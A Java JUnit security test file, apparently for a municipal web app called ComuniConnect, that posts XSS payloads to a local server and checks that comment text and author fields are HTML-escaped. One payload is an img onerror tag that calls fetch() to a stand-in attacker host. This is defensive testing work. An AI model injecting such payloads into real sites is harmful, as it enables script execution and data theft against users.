package it.comuniconnect.tests;

import org.junit.jupiter.api.MethodOrderer;
import org.junit.jupiter.api.Order;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.TestMethodOrder;
import org.junit.jupiter.api.extension.ExtensionContext;
import org.junit.jupiter.api.extension.RegisterExtension;
import org.junit.jupiter.api.extension.TestWatcher;

import java.io.IOException;
import java.net.CookieManager;
import java.net.CookiePolicy;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Duration;
import java.util.Optional;
import java.util.concurrent.atomic.AtomicInteger;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

@TestMethodOrder(MethodOrderer.OrderAnnotation.class)
class HtmlInjectionSecurityTest {

    private static final String BASE_URL = System.getProperty("base.url", "http://localhost:8010");
    private static final AtomicInteger PASSED = new AtomicInteger();
    private static final AtomicInteger FAILED = new AtomicInteger();

    @RegisterExtension
    static final OutcomePrinter OUTCOME_PRINTER = new OutcomePrinter();

    @AfterAll
    static void printSummary() {
        System.out.println("===== TEST RESULT =====");
        System.out.println("PASSED: " + PASSED.get());
        System.out.println("FAILED: " + FAILED.get());
        System.out.println(FAILED.get() == 0 ? "OVERALL: PASSED" : "OVERALL: FAILED");
    }

    // Il markup nel TESTO del commento deve essere codificato in output.
    @Test
    @Order(1)
    void scriptInCommentTextMustBeEscaped() throws Exception {
        Session op = login("l.ferrara", "Operator!2024");
        op.post("/api/comments", "{\"author\":\"Comune\",\"text\":\"<script>alert('COMUNI-XSS')</script>\"}");

        HttpResponse<String> board = op.get("/api/board");
        assertTrue(board.statusCode() < 500, "La richiesta non deve causare un errore interno");
        assertFalse(board.body().contains("<script"),
                "Il markup nel testo del commento deve essere codificato (atteso &lt;script&gt;)");
    }

    // Il markup nell'AUTORE del commento deve essere codificato in output.
    @Test
    @Order(2)
    void markupInAuthorMustBeEscaped() throws Exception {
        Session op = login("l.ferrara", "Operator!2024");
        op.post("/api/comments",
                "{\"author\":\"<img src=x onerror='fetch(\\\"//evil.example/COMUNI-OWNED\\\")'>\",\"text\":\"ok\"}");

        HttpResponse<String> board = op.get("/api/board");
        assertTrue(board.statusCode() < 500, "La richiesta non deve causare un errore interno");
        assertFalse(board.body().contains("<img"),
                "Il markup nell'autore del commento deve essere codificato (atteso &lt;img)");
    }

    private static Session login(String username, String password) throws Exception {
        Session session = new Session();
        String payload = "{\"username\":\"" + username + "\",\"password\":\"" + password + "\"}";
        HttpResponse<String> response = session.post("/api/auth/login", payload);
        assertEquals(200, response.statusCode(), "Login fallito verso " + BASE_URL + " con utente " + username);
        return session;
    }

    private static class OutcomePrinter implements TestWatcher {
        @Override
        public void testSuccessful(ExtensionContext context) {
            PASSED.incrementAndGet();
        }

        @Override
        public void testFailed(ExtensionContext context, Throwable cause) {
            FAILED.incrementAndGet();
            String reason = Optional.ofNullable(cause).map(Throwable::getMessage).orElse("N/A");
            System.out.println("[FAILED] " + context.getDisplayName() + " -> " + reason);
        }
    }

    private static class Session {
        private final HttpClient client;

        private Session() {
            CookieManager cookieManager = new CookieManager();
            cookieManager.setCookiePolicy(CookiePolicy.ACCEPT_ALL);
            this.client = HttpClient.newBuilder()
                    .cookieHandler(cookieManager)
                    .connectTimeout(Duration.ofSeconds(5))
                    .build();
        }

        private HttpResponse<String> post(String path, String jsonBody) throws IOException, InterruptedException {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(BASE_URL + path))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonBody))
                    .timeout(Duration.ofSeconds(15))
                    .build();
            return client.send(request, HttpResponse.BodyHandlers.ofString());
        }

        private HttpResponse<String> get(String path) throws IOException, InterruptedException {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(BASE_URL + path))
                    .GET()
                    .timeout(Duration.ofSeconds(15))
                    .build();
            return client.send(request, HttpResponse.BodyHandlers.ofString());
        }
    }
}
